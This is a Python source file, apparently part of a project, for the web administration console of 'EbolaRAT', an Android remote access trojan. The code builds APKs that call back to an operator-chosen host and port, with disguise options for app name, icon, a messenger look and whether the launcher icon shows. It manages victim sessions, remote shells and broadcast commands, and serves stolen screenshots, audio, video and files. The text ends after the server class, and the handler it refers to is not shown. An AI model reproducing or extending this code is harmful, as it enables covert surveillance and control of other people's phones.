#!/usr/bin/python
# -*- coding: utf-8 -*-
"""
Console web simple d'administration d'EbolaRAT.

S'execute dans le meme processus que le bot Telegram (ebolarat_bot.py) et
reutilise le ServerControl existant : aucune modification du protocole, de
l'APK ni du serveur multiclient.

  - serveur HTTP stdlib (ThreadingHTTPServer) dans un thread daemon ;
  - authentification HTTP Basic (WEB_USER / WEB_PASSWORD) : aucune session,
    aucun cookie, aucune page de login ;
  - API JSON minimale consommee par une page unique (web_console_ui/) qui
    interroge l'etat et les nouveaux evenements par polling ;
  - fichiers de Dumps/ servis en lecture seule (avec support Range).

Securite : ecouter sur 127.0.0.1 derriere un reverse proxy HTTPS (Caddy).
"""

import base64
import binascii
import hashlib
import hmac
import json
import logging
import os
import re
import secrets
import shutil
import struct
import subprocess
import sys
import threading
import time
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, quote, unquote, urlsplit

from multiclient_server import DUMP_DIR
from token_store import TokenStore, update_env_value

LOG = logging.getLogger("web_console")

STATIC_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "web_console_ui")
MAX_BODY_BYTES = 64 * 1024
MAX_COMMAND_CHARS = 4000
MAX_EVENT_TEXT_CHARS = 50000
EVENT_BUFFER_SIZE = 500
INITIAL_EVENTS = 100
MUTATION_HEADER = "X-Requested-With"
MUTATION_HEADER_VALUE = "ebola-console"
MAX_ICON_BYTES = 8 * 1024 * 1024
MAX_BUILD_LOG_CHARS = 24000
MAX_BUILD_JOBS = 12
_ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[ -/]*[@-~]")
_ICON_TOKEN_RE = re.compile(r"^[a-f0-9]{8,32}$")

APP_CSP = (
    "default-src 'self'; img-src 'self' data: blob:; media-src 'self' blob:; "
    "style-src 'self'; script-src 'self'; connect-src 'self'; object-src 'none'; "
    "base-uri 'none'; form-action 'self'; frame-ancestors 'none'"
)

# Types servis en ligne depuis Dumps/. Tout le reste est force en telechargement.
INLINE_TYPES = {
    ".jpg": "image/jpeg", ".jpeg": "image/jpeg", ".png": "image/png",
    ".gif": "image/gif", ".webp": "image/webp",
    ".mp3": "audio/mpeg", ".m4a": "audio/mp4", ".aac": "audio/aac",
    ".ogg": "audio/ogg", ".wav": "audio/wav",
    ".mp4": "video/mp4", ".webm": "video/webm",
}
_KINDS_BY_PREFIX = {
    "image": "image", "screenshot": "screenshot", "audio": "audio",
    "video": "video", "file": "file",
}
_KINDS_BY_EXT = {
    ".jpg": "image", ".jpeg": "image", ".png": "screenshot", ".gif": "image",
    ".webp": "image", ".mp3": "audio", ".m4a": "audio", ".aac": "audio",
    ".ogg": "audio", ".wav": "audio", ".mp4": "video", ".webm": "video",
    ".mkv": "video",
}


# ===========================================================================
# Helpers
# ===========================================================================
def _format_session(session, label=None):
    """Vue JSON minimale et sure d'une session (jamais l'objet socket)."""
    if session is None:
        return None
    info = getattr(session, "device_info", None)
    model = info.get("model", "-") if isinstance(info, dict) else "-"
    addr = getattr(session, "addr", None)
    return {
        "session_id": getattr(session, "session_id", "") or "",
        "client_id": getattr(session, "client_id", None),
        "label": label,
        "model": model or "-",
        "state": getattr(session, "state", "?"),
        "addr": f"{addr[0]}:{addr[1]}" if addr else "-",
    }


def _file_kind(name):
    prefix = name.split("_", 1)[0].lower()
    if prefix in _KINDS_BY_PREFIX:
        return _KINDS_BY_PREFIX[prefix]
    ext = os.path.splitext(name)[1].lower()
    return _KINDS_BY_EXT.get(ext, "file")


def _content_disposition(disposition, name):
    fallback = re.sub(r"[^A-Za-z0-9_.-]", "_", name) or "fichier"
    return (f"{disposition}; filename=\"{fallback}\"; "
            f"filename*=UTF-8''{quote(name)}")


# --- validation des parametres de compilation ------------------------------
def _sha256_file(path):
    digest = hashlib.sha256()
    with open(path, "rb") as fh:
        while True:
            chunk = fh.read(65536)
            if not chunk:
                break
            digest.update(chunk)
    return digest.hexdigest()


def _validate_build_ip(value):
    value = str(value or "").strip()
    if not value or len(value) > 253:
        raise ValueError("IP ou nom d'hôte invalide.")
    if re.fullmatch(r"[0-9.]+", value):
        parts = value.split(".")
        if len(parts) != 4 or any(not p.isdigit() or not 0 <= int(p) <= 255 for p in parts):
            raise ValueError("Adresse IP invalide (exemple : 192.168.1.174).")
        return value
    host_re = re.compile(
        r"^(?=.{1,253}$)[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?"
        r"(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*$")
    if not host_re.match(value):
        raise ValueError("IP ou nom d'hôte invalide "
                         "(exemple : 192.168.1.174 ou vps.mondomaine.com).")
    return value


def _validate_build_port(value):
    if isinstance(value, bool):
        raise ValueError("Port invalide (1 à 65535).")
    try:
        port = int(str(value).strip())
    except (TypeError, ValueError):
        raise ValueError("Port invalide (1 à 65535).")
    if not 1 <= port <= 65535:
        raise ValueError("Port invalide (1 à 65535).")
    return port


def _validate_app_name(value):
    if value is None:
        return None
    if not isinstance(value, str):
        raise ValueError("Nom de l'application invalide.")
    name = value.strip()
    if not name:
        return None
    if len(name) > 80:
        raise ValueError("Nom de l'application trop long (80 caractères maximum).")
    if any(ord(ch) < 32 or ord(ch) == 127 for ch in name):
        raise ValueError("Nom de l'application invalide (caractères de contrôle interdits).")
    return name


def _sanitize_apk_name(raw, app_name=None):
    raw = raw if isinstance(raw, str) else ""
    raw = raw.strip()
    if not raw:
        base = re.sub(r"[^A-Za-z0-9]+", "_", app_name or "app").strip("_")[:48] or "app"
        raw = base + ".apk"
    raw = raw.replace("\\", "/").rsplit("/", 1)[-1].strip()
    if not raw.lower().endswith(".apk"):
        raw += ".apk"
    stem = raw[:-4]
    stem = re.sub(r"[^A-Za-z0-9._-]+", "_", stem).strip("._-") or "app"
    if len(stem) > 70:
        stem = stem[:70].rstrip("._-") or "app"
    return stem + ".apk"


def _validate_shared_token(value):
    if value is None:
        return None
    if not isinstance(value, str):
        raise ValueError("Token invalide.")
    token = value.strip()
    if not token:
        return None
    if len(token) > 200:
        raise ValueError("Token trop long (200 caractères maximum).")
    if any(ord(ch) < 32 or ord(ch) == 127 for ch in token):
        raise ValueError("Token invalide (caractères de contrôle interdits).")
    return token


def _valid_icon_bytes(data, ext):
    """Verifie les octets magiques d'une icone PNG/JPG (validation legere)."""
    if not data:
        return False, "Image vide."
    if ext == ".png":
        if len(data) < 33 or not data.startswith(b"\x89PNG\r\n\x1a\n"):
            return False, "Fichier PNG invalide."
        if data[12:16] != b"IHDR":
            return False, "Fichier PNG invalide."
        width, height = struct.unpack(">II", data[16:24])
        if not (1 <= width <= 8192 and 1 <= height <= 8192):
            return False, "Dimensions PNG invalides (8192 px maximum)."
        return True, ""
    if ext == ".jpg":
        if len(data) < 64 or not data.startswith(b"\xff\xd8\xff"):
            return False, "Fichier JPG invalide."
        return True, ""
    return False, "Format d'image non supporte (PNG ou JPG)."


class EventBuffer:
    """Tampon circulaire thread-safe des derniers evenements (id croissant)."""

    def __init__(self, max_events=EVENT_BUFFER_SIZE):
        self._items = deque(maxlen=max_events)
        self._next_id = 1
        self._lock = threading.Lock()

    def add(self, event):
        with self._lock:
            item = dict(event)
            item["id"] = self._next_id
            self._next_id += 1
            self._items.append(item)
            return item

    def last_id(self):
        with self._lock:
            return self._items[-1]["id"] if self._items else 0

    def since(self, after_id):
        """Evenements d'id > after_id. after_id <= 0 : les 100 derniers."""
        with self._lock:
            last = self._items[-1]["id"] if self._items else 0
            if after_id <= 0:
                start = max(0, last - INITIAL_EVENTS)
                items = [dict(e) for e in self._items if e["id"] > start]
            else:
                items = [dict(e) for e in self._items if e["id"] > after_id]
            return items, last


# ===========================================================================
# Compilation APK (sous-processus ebolarat.py --build)
# ===========================================================================
class BuildManager:
    """Gere les compilations APK lancees depuis la console web.

    Un seul build a la fois (Gradle est gourmand) ; le sous-processus execute
    la meme chaine que la CLI (`ebolarat.py --build`) dans le depot courant.
    Les APK produits vont dans builds_dir (web_builds/ par defaut).
    """

    def __init__(self, project_root, builds_dir=None, max_log_chars=MAX_BUILD_LOG_CHARS):
        self.project_root = os.path.abspath(project_root)
        self.builds_dir = os.path.abspath(
            builds_dir or os.path.join(self.project_root, "web_builds"))
        self.icons_dir = os.path.join(self.builds_dir, "icons")
        self.max_log_chars = int(max_log_chars)
        self._lock = threading.Lock()
        self._jobs = deque(maxlen=MAX_BUILD_JOBS)
        self._latest = None
        self._running = None

    # --- disponibilite ------------------------------------------------------
    @staticmethod
    def _find_android_sdk():
        candidates = [
            os.environ.get("ANDROID_HOME"),
            os.environ.get("ANDROID_SDK_ROOT"),
            os.path.join(os.path.expanduser("~"), "AppData", "Local", "Android", "Sdk"),
            "C:\\android-sdk",
            os.path.join(os.path.expanduser("~"), "Android", "Sdk"),
        ]
        for candidate in candidates:
            if candidate and os.path.isdir(os.path.join(candidate, "platforms")):
                return candidate
        return None

    def availability(self):
        root = self.project_root
        cli = os.path.isfile(os.path.join(root, "ebolarat.py"))
        project = os.path.isfile(os.path.join(
            root, "Android_Code", "app", "src", "main", "java",
            "com", "example", "reverseshell2", "config.java"))
        legacy = os.path.isfile(os.path.join(
            root, "Compiled_apk", "smali", "com", "example",
            "reverseshell2", "config.smali"))
        gradlew = "gradlew.bat" if os.name == "nt" else "gradlew"
        gradle = os.path.isfile(os.path.join(root, "Android_Code", gradlew))
        java = bool(shutil.which("java") or os.environ.get("JAVA_HOME"))
        sdk = bool(self._find_android_sdk())
        return {
            "supported": bool(cli and project and not legacy),
            "legacy": legacy,
            "project": project,
            "cli": cli,
            "gradle": gradle,
            "java": java,
            "sdk": sdk,
        }

    # --- etat ---------------------------------------------------------------
    @staticmethod
    def _job_summary(job, include_log=False):
        if job is None:
            return None
        result = {
            "id": job["id"],
            "status": job["status"],
            "started_at": job["started_at"],
            "finished_at": job["finished_at"],
            "params": dict(job["params"]),
            "exit_code": job["exit_code"],
            "error": job["error"],
            "output_name": job["output_name"],
            "output_url": job["output_url"],
            "output_size": job["output_size"],
            "sha256": job["sha256"],
        }
        if include_log:
            result["log"] = job["log"]
        return result

    def state(self):
        with self._lock:
            building = self._running is not None
            latest = self._job_summary(self._latest, include_log=True)
            jobs = [self._job_summary(job) for job in reversed(self._jobs)]
        return {
            "ok": True,
            "availability": self.availability(),
            "building": building,
            "job": latest,
            "jobs": jobs,
            "artifacts": self.list_artifacts(),
        }

    # --- icones uploadees ---------------------------------------------------
    def _prune_icons(self):
        try:
            cutoff = time.time() - 24 * 3600
            with os.scandir(self.icons_dir) as it:
                for entry in it:
                    try:
                        if entry.is_file() and entry.stat().st_mtime < cutoff:
                            os.remove(entry.path)
                    except OSError:
                        pass
        except OSError:
            pass

    def save_icon(self, data, ext):
        ok, err = _valid_icon_bytes(data, ext)
        if not ok:
            return False, err
        if len(data) > MAX_ICON_BYTES:
            return False, "Image trop volumineuse (8 Mo maximum)."
        try:
            os.makedirs(self.icons_dir, exist_ok=True)
        except OSError as exc:
            return False, f"Dossier des icônes inaccessible : {exc}"
        self._prune_icons()
        token = secrets.token_hex(8)
        path = os.path.join(self.icons_dir, f"icon_{token}{ext}")
        try:
            with open(path, "wb") as fh:
                fh.write(data)
        except OSError as exc:
            return False, f"Enregistrement de l'icône impossible : {exc}"
        return True, {"token": token, "url": f"/api/build/icon/{token}", "size": len(data)}

    def _icon_path(self, token):
        if not isinstance(token, str) or not _ICON_TOKEN_RE.match(token):
            return None
        for ext in (".png", ".jpg"):
            path = os.path.join(self.icons_dir, f"icon_{token}{ext}")
            if os.path.isfile(path):
                return path
        return None

    def resolve_icon(self, token):
        path = self._icon_path(token)
        if path is None:
            return None
        ctype = "image/png" if path.lower().endswith(".png") else "image/jpeg"
        return path, ctype

    # --- artefacts APK ------------------------------------------------------
    def resolve_artifact(self, raw_name):
        name = raw_name or ""
        if (not name or name.startswith(".") or "/" in name or "\\" in name
                or "\x00" in name or not name.lower().endswith(".apk")):
            return None, None
        root = os.path.realpath(self.builds_dir)
        candidate = os.path.realpath(os.path.join(root, name))
        try:
            if (candidate == root or os.path.dirname(candidate) != root
                    or os.path.commonpath([root, candidate]) != root):
                return None, None
        except ValueError:
            return None, None
        if not os.path.isfile(candidate):
            return None, None
        return candidate, name

    def list_artifacts(self):
        items = []
        try:
            with os.scandir(self.builds_dir) as it:
                for entry in it:
                    try:
                        if (entry.name.startswith(".") or not entry.is_file(follow_symlinks=False)
                                or not entry.name.lower().endswith(".apk")):
                            continue
                        st = entry.stat(follow_symlinks=False)
                    except OSError:
                        continue
                    items.append({
                        "name": entry.name,
                        "size": st.st_size,
                        "mtime": st.st_mtime,
                        "url": "/builds/" + quote(entry.name),
                    })
        except OSError:
            pass
        items.sort(key=lambda item: (item["mtime"], item["name"]), reverse=True)
        return items

    # --- lancement ----------------------------------------------------------
    @staticmethod
    def _as_bool(value):
        if isinstance(value, bool):
            return value
        return str(value or "").strip().lower() in ("1", "true", "yes", "on", "oui")

    def _prepare(self, data):
        avail = self.availability()
        if avail["legacy"]:
            raise ValueError(
                "Compiled_apk est présent : la compilation avec nom, icône et UI nécessite "
                "le projet Gradle Android_Code. Retirez ou renommez Compiled_apk.")
        if not avail["cli"] or not avail["project"]:
            raise ValueError(
                "Projet Android_Code ou ebolarat.py introuvable sur cette machine : "
                "compilation impossible.")
        ip = _validate_build_ip(data.get("ip"))
        port = _validate_build_port(data.get("port", 3389))
        app_name = _validate_app_name(data.get("app_name"))
        ui = str(data.get("ui") or "classic").strip().lower()
        if ui not in ("classic", "messenger"):
            raise ValueError("Interface invalide (classic ou messenger).")
        visible_icon = self._as_bool(data.get("visible_icon")) or ui == "messenger"
        raw_apk = data.get("apk_name")
        if raw_apk is not None and not isinstance(raw_apk, str):
            raise ValueError("Nom de fichier APK invalide.")
        apk_name = _sanitize_apk_name(raw_apk, app_name)
        icon_token = data.get("icon_token")
        if icon_token is not None and not isinstance(icon_token, str):
            raise ValueError("Icône invalide.")
        icon_token = (icon_token or "").strip()
        icon_path = None
        if icon_token:
            icon_path = self._icon_path(icon_token)
            if icon_path is None:
                raise ValueError("Icône introuvable : renvoyez l'image.")
        token = _validate_shared_token(data.get("token"))
        try:
            os.makedirs(self.builds_dir, exist_ok=True)
        except OSError as exc:
            raise ValueError(f"Dossier de sortie inaccessible : {exc}")
        out_path = os.path.join(self.builds_dir, apk_name)
        cmd = [
            sys.executable, "-u", os.path.join(self.project_root, "ebolarat.py"),
            "--build", "-i", ip, "-p", str(port), "-o", out_path, "--ui", ui,
        ]
        if app_name:
            cmd.append(f"--app-name={app_name}")
        if icon_path:
            cmd += ["--app-icon", icon_path]
        if ui == "classic" and visible_icon:
            cmd.append("--icon")
        if token:
            cmd.append(f"--token={token}")
        params = {
            "ip": ip,
            "port": port,
            "app_name": app_name or "",
            "apk_name": apk_name,
            "ui": ui,
            "visible_icon": bool(visible_icon),
            "icon": bool(icon_path),
            "token_set": bool(token),
        }
        return params, cmd, out_path

    def start_build(self, data):
        try:
            params, cmd, out_path = self._prepare(data)
        except ValueError as exc:
            return False, {"ok": False, "error": str(exc)}, 400
        with self._lock:
            if self._running is not None:
                return False, {"ok": False,
                               "error": "Une compilation est déjà en cours. Attendez sa fin."}, 409
            job = {
                "id": secrets.token_hex(6),
                "status": "running",
                "started_at": time.time(),
                "finished_at": None,
                "params": params,
                "exit_code": None,
                "error": "",
                "output_name": "",
                "output_url": "",
                "output_size": 0,
                "sha256": "",
                "log": "",
            }
            self._jobs.append(job)
            self._latest = job
            self._running = job
            thread = threading.Thread(target=self._run_job, args=(job, cmd, out_path),
                                      name="web-build", daemon=True)
        thread.start()
        return True, {"ok": True, "job": self._job_summary(job)}, 200

    def _append_log(self, job, line):
        with self._lock:
            log = job["log"] + line + "\n"
            if len(log) > self.max_log_chars:
                log = log[-self.max_log_chars:]
            job["log"] = log

    def _run_job(self, job, cmd, out_path):
        env = os.environ.copy()
        env["PYTHONIOENCODING"] = "utf-8"
        env["PYTHONUNBUFFERED"] = "1"
        kwargs = {}
        if os.name == "nt":
            kwargs["creationflags"] = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        try:
            proc = subprocess.Popen(
                cmd, cwd=self.project_root, stdin=subprocess.DEVNULL,
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, encoding="utf-8", errors="replace", bufsize=1,
                env=env, **kwargs)
        except Exception as exc:
            message = f"Lancement de la compilation impossible : {exc}"
            self._append_log(job, message)
            with self._lock:
                job["finished_at"] = time.time()
                job["status"] = "error"
                job["error"] = message
                if self._running is job:
                    self._running = None
            return
        exit_code = None
        try:
            for raw_line in proc.stdout:
                line = _ANSI_RE.sub("", raw_line).replace("\r", "").rstrip("\n")
                if line:
                    self._append_log(job, line)
            exit_code = proc.wait()
        except Exception as exc:
            self._append_log(job, f"Lecture du journal interrompue : {exc}")
        with self._lock:
            job["exit_code"] = exit_code
            job["finished_at"] = time.time()
            if exit_code == 0 and os.path.isfile(out_path):
                job["status"] = "success"
                job["output_name"] = os.path.basename(out_path)
                job["output_url"] = "/builds/" + quote(job["output_name"])
                job["output_size"] = os.path.getsize(out_path)
                try:
                    job["sha256"] = _sha256_file(out_path)
                except OSError:
                    job["sha256"] = ""
                if not job["log"].strip():
                    job["log"] = "Compilation terminee.\n"
            else:
                job["status"] = "error"
                job["error"] = (
                    f"La compilation a échoué (code {exit_code}). Consultez le journal."
                    if exit_code not in (0, None)
                    else "Le script de build s'est terminé sans produire d'APK.")
            if self._running is job:
                self._running = None


# ===========================================================================
# Console web
# ===========================================================================
class WebConsole:
    """Serveur HTTP de la console web, branche sur un ServerControl existant."""

    def __init__(self, control, host="127.0.0.1", port=8080, user="admin",
                 password="", dumps_dir=None, static_dir=None,
                 project_root=None, builds_dir=None, control_token="",
                 bot_supervisor=None):
        self.control = control
        self.host = (host or "127.0.0.1").strip()
        self.port = int(port)
        self.user = (user or "admin").strip() or "admin"
        self.password = password or ""
        self.dumps_dir = os.path.abspath(dumps_dir or DUMP_DIR)
        self.static_dir = os.path.abspath(static_dir or STATIC_DIR)
        self.project_root = os.path.abspath(
            project_root or os.path.dirname(os.path.abspath(__file__)))
        self.builds = BuildManager(self.project_root, builds_dir=builds_dir)
        self.tokens = TokenStore(os.path.join(self.project_root, "web_tokens.json"))
        self.control_token = control_token or ""
        self.bot_supervisor = bot_supervisor
        self.events = EventBuffer(EVENT_BUFFER_SIZE)
        self._client_stats = {}
        self._client_stats_lock = threading.Lock()
        self._shell_clients = set()
        self._shell_lock = threading.Lock()
        self._httpd = None
        self._thread = None
        self._start_lock = threading.Lock()

    # --- cycle de vie -------------------------------------------------------
    @property
    def running(self):
        return self._httpd is not None

    def start(self):
        if not self.password:
            raise ValueError("WEB_PASSWORD est vide : console web desactivee")
        with self._start_lock:
            if self._httpd is not None:
                return
            self.control.add_listener(self._on_server_event)
            try:
                httpd = _ConsoleHTTPServer((self.host, self.port), _ConsoleHandler, self)
            except Exception:
                self.control.remove_listener(self._on_server_event)
                raise
            self._httpd = httpd
            self.port = httpd.server_address[1]
            self._thread = threading.Thread(
                target=_serve_loop, args=(httpd,), name="web-console", daemon=True)
            self._thread.start()
        LOG.info("Console web en ecoute sur http://%s:%s", self.host, self.port)

    def stop(self):
        if self.bot_supervisor is not None:
            try:
                self.bot_supervisor.stop()
            except Exception:
                LOG.exception("Arret du bot Telegram supervise")
        with self._start_lock:
            httpd, self._httpd = self._httpd, None
            thread, self._thread = self._thread, None
        self.control.remove_listener(self._on_server_event)
        if httpd is not None:
            httpd.stop_event.set()
            try:
                httpd.server_close()
            except Exception:
                pass
            if (thread is not None and thread.is_alive()
                    and thread is not threading.current_thread()):
                thread.join(timeout=2.0)
        with self._shell_lock:
            self._shell_clients.clear()

    # --- etat shell (deduit des reponses "shell" et des commandes web) ------
    def _mark_shell(self, client_id, active):
        if not client_id:
            return
        with self._shell_lock:
            if active:
                self._shell_clients.add(client_id)
            else:
                self._shell_clients.discard(client_id)

    def _is_shell(self, client_id):
        if not client_id:
            return False
        with self._shell_lock:
            return client_id in self._shell_clients

    def _clear_shell(self):
        with self._shell_lock:
            self._shell_clients.clear()

    # --- evenements serveur -> buffer JSON ----------------------------------
    def _on_server_event(self, event):
        try:
            self._handle_server_event(event)
        except Exception:
            LOG.exception("Evenement serveur ignore")

    def _handle_server_event(self, event):
        if not isinstance(event, dict):
            return
        etype = event.get("type")
        if not etype:
            return
        session = event.get("session")
        label = None
        if session is not None:
            getter = getattr(self.control, "session_label", None)
            if callable(getter):
                try:
                    label = getter(session)
                except Exception:
                    label = None
        pub = _format_session(session, label) if session is not None else None
        stats = None
        if etype in ("session_authenticated", "session_closed") and pub is not None:
            stats = self._record_client_event(etype, pub, session)
        out = {"type": etype, "ts": time.time()}
        if pub is not None:
            out["session"] = pub
            out["client_id"] = pub.get("client_id")
            out["session_id"] = pub.get("session_id")
            if stats is not None and etype == "session_authenticated":
                out["reconnect_count"] = int(stats.get("reconnects", 0) or 0)
                out["last_close_reason"] = str(stats.get("last_close_reason", "") or "")
        if etype == "response":
            action = str(event.get("action", "") or "")
            text = event.get("text", "")
            if not isinstance(text, str):
                text = str(text)
            if len(text) > MAX_EVENT_TEXT_CHARS:
                text = text[:MAX_EVENT_TEXT_CHARS] + "\n[...]"
            out["action"] = action
            out["text"] = text
            if action.lower() == "shell" and pub is not None:
                low = text.lower()
                if "starting shell" in low:
                    self._mark_shell(pub.get("client_id"), True)
                elif "exiting shell" in low:
                    self._mark_shell(pub.get("client_id"), False)
        elif etype == "file_saved":
            out["file"] = os.path.basename(str(event.get("path", "") or ""))
            out["kind"] = str(event.get("kind", "File") or "File")
            try:
                out["size"] = int(event.get("size", 0) or 0)
            except (TypeError, ValueError):
                out["size"] = 0
            out["action"] = str(event.get("action", "") or "")
        elif etype == "pending_commands_flushed":
            try:
                out["count"] = int(event.get("count", 0) or 0)
            except (TypeError, ValueError):
                out["count"] = 0
        elif etype == "server_started":
            out["host"] = event.get("host", "")
            out["port"] = event.get("port", 0)
        elif etype == "server_stopped":
            self._clear_shell()
        elif etype == "session_closed" and pub is not None:
            self._mark_shell(pub.get("client_id"), False)
        self.events.add(out)

    def log_command(self, command, session_info, queued=False, message="", shell=False):
        event = {
            "type": "command", "ts": time.time(), "source": "web",
            "command": command, "queued": bool(queued), "message": message or "",
            "shell": bool(shell),
        }
        if session_info:
            event.update({
                "client_id": session_info.get("client_id"),
                "session_id": session_info.get("session_id"),
                "session": {
                    "session_id": session_info.get("session_id"),
                    "client_id": session_info.get("client_id"),
                    "model": session_info.get("model"),
                    "state": session_info.get("state"),
                    "addr": session_info.get("addr"),
                },
            })
        return self.events.add(event)

    def log_broadcast(self, command, sent, total, message=""):
        return self.events.add({
            "type": "broadcast", "ts": time.time(), "source": "web",
            "command": command, "sent": int(sent), "total": int(total),
            "message": message or "",
        })

    # --- statistiques de reconnexion / diagnostic client --------------------
    @staticmethod
    def _parse_diag_last_close(diag):
        if not diag:
            return ""
        text = str(diag)
        # Le client remplace les espaces par "_" dans le diag ("..._age=0s_...").
        match = re.search(r"lastClose=(.*?)_age=", text)
        if match:
            return match.group(1)
        match = re.search(r"(?:^|\s)lastClose=([^\s]+)", text)
        return match.group(1) if match else ""

    def _record_client_event(self, etype, pub, session):
        client_id = (pub or {}).get("client_id")
        if not client_id:
            return None
        now = time.time()
        try:
            diag = str(getattr(session, "diag", "") or "")[:2000]
        except Exception:
            diag = ""
        with self._client_stats_lock:
            stats = self._client_stats.get(client_id)
            if stats is None:
                stats = {
                    "connects": 0, "reconnects": 0, "online": False,
                    "last_connected_at": None, "last_closed_at": None,
                    "last_close_reason": "", "last_diag": "",
                }
                self._client_stats[client_id] = stats
            if etype == "session_authenticated":
                if stats["connects"] > 0:
                    stats["reconnects"] += 1
                stats["connects"] += 1
                stats["online"] = True
                stats["last_connected_at"] = now
                if diag:
                    stats["last_diag"] = diag
                    reason = self._parse_diag_last_close(diag)
                    if reason and reason != "aucun":
                        stats["last_close_reason"] = reason
                return dict(stats)
            if etype == "session_closed":
                stats["online"] = False
                stats["last_closed_at"] = now
                return dict(stats)
        return None

    def _client_stats_snapshot(self, client_id):
        with self._client_stats_lock:
            return dict(self._client_stats.get(client_id) or {})

    # --- etat / fichiers ----------------------------------------------------
    def build_state(self):
        status = self.control.status()
        sessions = []
        for s in self.control.sessions():
            client_id = s.get("client_id")
            stats = self._client_stats_snapshot(client_id)
            try:
                diag = str(getattr(s.get("session"), "diag", "") or "")
            except Exception:
                diag = ""
            diag = (diag or str(stats.get("last_diag") or ""))[:2000]
            sessions.append({
                "index": s.get("index"),
                "session_id": s.get("session_id"),
                "client_id": client_id,
                "label": s.get("label"),
                "model": s.get("model"),
                "state": s.get("state"),
                "alive": bool(s.get("alive")),
                "is_active": bool(s.get("is_active")),
                "addr": s.get("addr"),
                "connected_at": s.get("connected_at"),
                "last_activity": s.get("last_activity"),
                "shell": self._is_shell(client_id),
                "diag": diag,
                "reconnects": int(stats.get("reconnects", 0) or 0),
                "last_close_reason": str(stats.get("last_close_reason", "") or ""),
            })
        active = status.get("active") or None
        return {
            "ok": True,
            "server": {
                "running": bool(status.get("running")),
                "host": status.get("host"),
                "port": status.get("port"),
                "last_error": status.get("last_error") or "",
                "session_count": status.get("session_count", 0),
                "pending_commands": status.get("pending_commands", 0),
                "active": active,
                "dumps_files": status.get("dumps_files", 0),
                "dumps_size_bytes": status.get("dumps_size_bytes", 0),
                "disk_free_bytes": status.get("disk_free_bytes"),
                "disk_total_bytes": status.get("disk_total_bytes"),
            },
            "sessions": sessions,
            "last_event_id": self.events.last_id(),
            "now": time.time(),
        }

    # --- token actif du serveur (synchronise avec .env) ---------------------
    def active_server_token(self):
        try:
            token = getattr(self.control, "auth_token", None)
            if not token:
                server = getattr(self.control, "server", None)
                token = getattr(server, "auth_token", None) if server is not None else None
            return str(token or "")
        except Exception:
            return ""

    def apply_server_token(self, token):
        """Ecrit EBOLARAT_TOKEN dans .env et l'applique au serveur en cours."""
        value = (token or "").strip() if isinstance(token, str) else ""
        env_path = os.path.join(self.project_root, ".env")
        update_env_value(env_path, "EBOLARAT_TOKEN", value)
        setter = getattr(self.control, "set_auth_token", None)
        if callable(setter):
            setter(value or None)
        else:
            try:
                self.control.auth_token = value or None
                server = getattr(self.control, "server", None)
                if server is not None:
                    server.auth_token = value or None
            except Exception:
                pass
        return value

    # --- API interne de controle (bot Telegram en mode distant) -------------
    def _control_label(self, session):
        getter = getattr(self.control, "session_label", None)
        if callable(getter):
            try:
                return getter(session)
            except Exception:
                return None
        return None

    def control_session_dict(self, session, index=0, is_active=False, alive=None):
        if session is None:
            return None
        info = _format_session(session, self._control_label(session))
        if alive is None:
            try:
                alive = bool(session.is_alive())
            except Exception:
                alive = True
        info["alive"] = bool(alive)
        info["index"] = index
        info["is_active"] = bool(is_active)
        return info

    def control_sessions(self):
        items = []
        for s in self.control.sessions():
            if not isinstance(s, dict):
                continue
            items.append({
                "index": s.get("index", 0),
                "session_id": s.get("session_id"),
                "client_id": s.get("client_id"),
                "label": s.get("label"),
                "model": s.get("model"),
                "state": s.get("state"),
                "alive": bool(s.get("alive")),
                "is_active": bool(s.get("is_active")),
                "addr": s.get("addr"),
                "connected_at": s.get("connected_at"),
                "last_activity": s.get("last_activity"),
            })
        return items

    def control_active(self):
        active = self.control.active_session()
        if active is None:
            return None
        return self.control_session_dict(active, is_active=True)

    def control_events(self, after):
        if after < 0:
            return [], self.events.last_id()
        items, last_id = self.events.since(after)
        enriched = []
        for ev in items:
            ev = dict(ev)
            if ev.get("type") == "file_saved" and ev.get("file"):
                ev["path"] = os.path.join(self.dumps_dir, ev["file"])
            enriched.append(ev)
        return enriched, last_id

    # --- bot Telegram supervise ---------------------------------------------
    def bot_state(self):
        supervisor = self.bot_supervisor
        if supervisor is None:
            return {
                "ok": True,
                "available": False,
                "reason": ("Console lancée dans le processus du bot Telegram (mode intégré). "
                           "Utilisez ebolarat_web.py pour démarrer/arrêter le bot depuis l'interface."),
                "status": None,
            }
        try:
            status = supervisor.state()
        except Exception as exc:
            LOG.exception("Etat du bot Telegram indisponible")
            status = {
                "running": False, "status": "error", "pid": None,
                "started_at": None, "finished_at": None, "exit_code": None,
                "error": f"Superviseur indisponible : {exc}", "log": "",
            }
        return {"ok": True, "available": True, "reason": "", "status": status}

    def list_files(self):
        entries = []
        try:
            with os.scandir(self.dumps_dir) as it:
                for entry in it:
                    try:
                        if entry.name.startswith(".") or not entry.is_file(follow_symlinks=False):
                            continue
                        st = entry.stat(follow_symlinks=False)
                    except OSError:
                        continue
                    entries.append({
                        "name": entry.name,
                        "size": st.st_size,
                        "mtime": st.st_mtime,
                        "kind": _file_kind(entry.name),
                        "url": "/files/" + quote(entry.name),
                    })
        except OSError:
            pass
        entries.sort(key=lambda e: (e["mtime"], e["name"]), reverse=True)
        return entries

    def resolve_file(self, raw_name):
        """Retourne (chemin absolu, nom) ou (None, None) si invalide/hors Dumps."""
        name = unquote(raw_name or "")
        if (not name or name.startswith(".") or "/" in name or "\\" in name
                or "\x00" in name):
            return None, None
        root = os.path.realpath(self.dumps_dir)
        candidate = os.path.realpath(os.path.join(root, name))
        try:
            if candidate == root or os.path.commonpath([root, candidate]) != root:
                return None, None
        except ValueError:
            return None, None
        if not os.path.isfile(candidate):
            return None, None
        return candidate, name


def _serve_loop(httpd):
    """Boucle d'acceptation simple : handle_request() avec timeout, arret propre."""
    while not httpd.stop_event.is_set():
        try:
            httpd.handle_request()
        except OSError:
            if httpd.stop_event.is_set():
                break
        except Exception:
            LOG.exception("Erreur boucle console web")


class _ConsoleHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True
    timeout = 0.2

